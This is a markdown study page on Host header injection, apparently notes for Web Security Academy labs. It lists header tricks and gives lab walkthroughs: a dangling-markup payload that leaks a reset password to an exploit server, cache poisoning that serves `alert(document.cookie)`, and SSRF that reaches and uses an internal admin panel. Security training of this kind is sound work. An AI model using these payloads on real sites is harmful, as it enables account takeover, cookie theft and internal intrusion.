[Home](../README.md) / [All topics](README.md) / HTTP and caching

# Host header injection

> **In plain words:** The site believes a false name for itself.

**On this page:** [What it is](#what-it-is) · [Impact](#impact) · [What to try](#what-to-try) · [Lab techniques](#lab-techniques)

## What it is

The `Host` header tells a server which website the browser wants. Problems start when the app trusts it without checking.

Some proxies choose the destination from this header, so a change may send the request elsewhere. Burp keeps the target and the header separate, which makes testing possible.

## Impact

1. Web cache poisoning
2. Password reset poisoning
3. Access to other sites on the same server
4. Bypassed security controls
5. Open redirects or injected content
6. Business logic flaws
7. Server-side flaws such as SQL injection

## What to try

### Changed values

```http
Host: vulnerable-website.com:bad-stuff-here
Host: notvulnerable-website.com
Host: hacked-subdomain.vulnerable-website.com
```

### Two Host headers

```http
GET /example HTTP/1.1
Host: vulnerable-website.com
Host: bad-stuff-here
```

### Full address in the request line

```http
GET https://vulnerable-website.com/ HTTP/1.1
Host: bad-stuff-here
```

### An indented header

```http
GET /example HTTP/1.1
    Host: bad-stuff-here
Host: vulnerable-website.com
```

### Other headers

Proxies use extra headers to pass on the original host. Try these:

- `X-Forwarded-Host`
- `X-Host`
- `X-Forwarded-Server`
- `X-HTTP-Host-Override`
- `Forwarded`

## Lab techniques

### 1. Password reset poisoning

- **Basic and middleware versions:** see [Authentication](04-authentication.md), items 13 and 14.
- **Dangling markup version:** the email contains the new password.
  1. Add a port to the Host header, such as `:80`. The site accepts it.
  2. View the raw email. Your port text appears inside a link.
  3. Change the username to `carlos` and break out of the link:

```http
Host: YOUR-LAB-ID.web-security-academy.net:'<a href="//YOUR-EXPLOIT-SERVER.exploit-server.net/?
```

  4. The text after `/?` is sent to your server. Read the new password in the log.

### 2. Web cache poisoning

1. Add `?cb=123` to the request, so you do not affect other users while testing.
2. Add a second Host header. Its value appears in the address of `/resources/js/tracking.js`.
3. On the exploit server, create `/resources/js/tracking.js` with `alert(document.cookie)`.
4. Put the exploit server's name in the second Host header.
5. Remove `?cb=123` and send the request until it is cached.

### 3. Authentication bypass

1. Open `/admin`. It says that only local users have access.
2. Change the Host header to `localhost`.

### 4. Routing-based SSRF

1. Put your Collaborator address in the Host header. A request arrives, so the server follows it.
2. In Intruder, turn off **Update Host header to match target**.
3. Test `192.168.0.1` to `192.168.0.254` as the Host. A `302` reply shows the admin panel.
4. Open `/admin`, copy the CSRF token and delete the user:

```text
GET /admin/delete?csrf=YOUR-TOKEN&username=carlos
```

### 5. SSRF through flawed parsing

The Host header is checked, but not when the request line contains the full address. Use the full lab address there and change the Host header. Continue as in lab 4.

### 6. Connection state attack

The server checks only the first request on a connection.

1. Create a group with a normal `GET /` request and a `GET /admin` request with `Host: 192.168.0.1`.
2. Send the group in sequence over a **single connection**.
3. The second request reaches the admin panel.

---

Previous: [Buffer overflow](34-buffer-overflow.md) | Next: [HTTP request smuggling](36-request-smuggling.md)
